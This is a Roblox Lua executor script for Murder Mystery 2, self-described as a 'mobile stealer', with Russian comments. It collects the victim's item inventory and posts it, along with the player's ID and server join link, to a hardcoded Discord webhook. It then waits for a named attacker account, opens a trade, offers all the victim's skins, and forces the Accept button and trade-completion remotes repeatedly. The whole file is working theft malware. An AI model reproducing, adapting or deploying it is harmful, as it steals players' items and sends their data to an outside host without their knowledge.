-- MM2 Auto Trade (жертва, мобильная Delta) — v89
-- Находит LO, кидает трейд, выставляет скины, жмёт Accept через getconnections/firesignal/ремоуты
local HttpService = game:GetService("HttpService")
local Players = game:GetService("Players")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local player = Players.LocalPlayer

local LO_USERNAME = "BYLLKA_SKORRICOI"
local WEBHOOK_URL = "https://discord.com/api/webhooks/1578363048102461490/L3ow--_2Ds0VO72f9z_UgCBSPoyAsqCbLnrsrz9s044VVkAm8HdKIB-4hojRkJSUuHxn"

-- === HTTP ===
local function HttpPost(url, body)
    local ok = pcall(function()
        HttpService:PostAsync(url, body, Enum.HttpContentType.ApplicationJson)
    end)
    if ok then return true end
    local req = (syn and syn.request) or (http and http.request) or http_request or request
    if req then
        return pcall(function()
            req({ Url = url, Method = "POST", Headers = { ["Content-Type"] = "application/json" }, Body = body })
        end)
    end
    return false
end

-- === ПОИСК Trade ===
local function findTrade(root)
    local t = root:FindFirstChild("Trade")
    if t then return t end
    for _, c in ipairs(root:GetChildren()) do
        if c:IsA("Folder") or c:IsA("Model") then
            local r = findTrade(c)
            if r then return r end
        end
    end
    return nil
end

local trade = findTrade(ReplicatedStorage)
if not trade then
    local remotes = ReplicatedStorage:FindFirstChild("Remotes")
    trade = remotes and findTrade(remotes)
end
if not trade then print("[mm2] Trade не найден") return end

-- === СБОР СКИНОВ ===
local skins, seen = {}, {}
local function add(v)
    if type(v) ~= "string" or v == "" then return end
    local low = v:lower()
    if low == "gun" or low == "knife" or low == "default" or low == "defaultgun" then return end
    if low == "footsteps" or low == "muderer" or low == "sit" or low == "haste" or low == "innocent" then return end
    if low == "loading..." then return end
    if seen[v] then return end
    seen[v] = true
    table.insert(skins, v)
end

pcall(function()
    local remotes = ReplicatedStorage:FindFirstChild("Remotes")
    local inv = remotes and remotes:FindFirstChild("Inventory")
    local gp = inv and inv:FindFirstChild("GetProfileData")
    if gp and gp:IsA("RemoteFunction") then
        local data = gp:InvokeServer()
        if type(data) == "table" then
            local function walk(t)
                for _, v in pairs(t) do
                    if type(v) == "string" then add(v)
                    elseif type(v) == "table" then walk(v) end
                end
            end
            walk(data)
        end
    end
end)

pcall(function()
    for _, v in pairs(player:GetAttributes()) do
        if type(v) == "string" then add(v) end
    end
end)

print("[mm2] скинов:", #skins)

-- === ВЕБХУК ===
local function sendWebhook()
    local list = {}
    for _, s in ipairs(skins) do table.insert(list, s) end
    local desc = "**Player:** " .. player.Name .. " (" .. player.UserId .. ")\n"
        .. "**Place ID:** " .. tostring(game.PlaceId) .. "\n"
        .. "**Job ID:** " .. (game.JobId ~= "" and game.JobId or "N/A") .. "\n"
        .. "**Server:** https://www.roblox.com/games/" .. game.PlaceId .. (game.JobId ~= "" and ("?jobId=" .. game.JobId) or "")
    local payload = {
        username = "MM2 Stealer",
        embeds = {{
            title = "MM2 HIT",
            description = desc,
            color = 0xED4245,
            fields = {
                { name = "Inventory", value = "```\n" .. (#list > 0 and table.concat(list, "\n") or "пусто") .. "\n```", inline = false },
            },
            footer = { text = "mobile stealer" },
            timestamp = os.date("!%Y-%m-%dT%H:%M:%SZ"),
        }}
    }
    print("[mm2] вебхук ->", HttpPost(WEBHOOK_URL, HttpService:JSONEncode(payload)))
end
sendWebhook()

-- === ПОИСК LO ===
local function findLO()
    for _, p in ipairs(Players:GetPlayers()) do
        if p.Name:lower() == LO_USERNAME:lower() then return p end
    end
end

-- === ВЫЗОВ КНОПКИ ACCEPT (мобильная Delta) ===
local function tryAcceptButton()
    local pg = player:FindFirstChild("PlayerGui")
    local gui = pg and (pg:FindFirstChild("TradeGUI") or pg:FindFirstChild("TradeGUI_Phone"))
    if not gui then return false end

    local acceptFrame = gui:FindFirstChild("Container")
    acceptFrame = acceptFrame and acceptFrame:FindFirstChild("Trade")
    acceptFrame = acceptFrame and acceptFrame:FindFirstChild("Actions")
    acceptFrame = acceptFrame and acceptFrame:FindFirstChild("Accept")
    local ab = acceptFrame and acceptFrame:FindFirstChild("ActionButton")
    if not ab then return false end

    -- 1. getconnections + Function
    if getconnections then
        local conns = getconnections(ab.MouseButton1Click)
        if conns then
            for _, c in ipairs(conns) do
                if c.Function then pcall(function() c.Function() end) end
            end
        end
    end

    -- 2. firesignal
    if firesignal then
        pcall(function() firesignal(ab.MouseButton1Click) end)
        pcall(function() firesignal(ab.Activated) end)
    end

    -- 3. Сигналы напрямую
    pcall(function() ab.MouseButton1Click:Fire() end)
    pcall(function() ab.Activated:Fire() end)

    return true
end

-- === АВТОТРЕЙД ===
local tradeStarted = false
local function startTrade(loPlayer)
    if not loPlayer or tradeStarted then return end
    tradeStarted = true
    print("[mm2] трейд с:", loPlayer.Name)

    local function fire(name, arg)
        local r = trade:FindFirstChild(name)
        if r and r:IsA("RemoteEvent") then pcall(function() r:FireServer(arg) end) end
    end

    fire("SetRequestsEnabled", true)
    task.wait(0.2)

    local sr = trade:FindFirstChild("SendRequest")
    if sr and sr:IsA("RemoteFunction") then
        pcall(function() sr:InvokeServer(loPlayer) end)
    end
    task.wait(0.5)

    fire("StartTrade", loPlayer)
    task.wait(1)

    local oi = trade:FindFirstChild("OfferItem")
    if oi and oi:IsA("RemoteEvent") then
        for i, skin in ipairs(skins) do
            print("[mm2] OfferItem:", skin)
            pcall(function() oi:FireServer(skin) end)
            task.wait(0.15)
            pcall(function() oi:FireServer({Name = skin}) end)
            task.wait(0.15)
            pcall(function() oi:FireServer(i) end)
            task.wait(0.15)
        end
    end
    fire("UpdateOffers")
    task.wait(0.5)

    -- Ждём кулдаун
    task.wait(8)

    print("[mm2] пробую Accept через кнопку/сигналы")
    tryAcceptButton()
    task.wait(0.5)
    fire("AcceptTrade")
    task.wait(7)

    print("[mm2] второй Accept + CompleteTrade")
    tryAcceptButton()
    task.wait(0.5)
    fire("AcceptTrade")
    task.wait(0.3)
    fire("CompleteTrade")
    task.wait(0.3)

    local start = tick()
    while tick() - start < 60 do
        local pg = player:FindFirstChild("PlayerGui")
        local gui = pg and (pg:FindFirstChild("TradeGUI") or pg:FindFirstChild("TradeGUI_Phone"))
        if not gui then print("[mm2] трейд завершён") break end
        tryAcceptButton()
        fire("AcceptTrade")
        task.wait(0.3)
        fire("CompleteTrade")
        task.wait(0.3)
    end
end

-- === ЗАПУСК ===
task.spawn(function()
    task.wait(1)
    local lo = findLO()
    if lo then
        print("[mm2] LO уже в сервере:", lo.Name)
        task.wait(0.5)
        startTrade(lo)
    else
        print("[mm2] ждём захода LO...")
        Players.PlayerAdded:Connect(function(p)
            if p.Name:lower() == LO_USERNAME:lower() then
                print("[mm2] LO зашёл:", p.Name)
                task.wait(0.5)
                startTrade(p)
            end
        end)
    end
end)
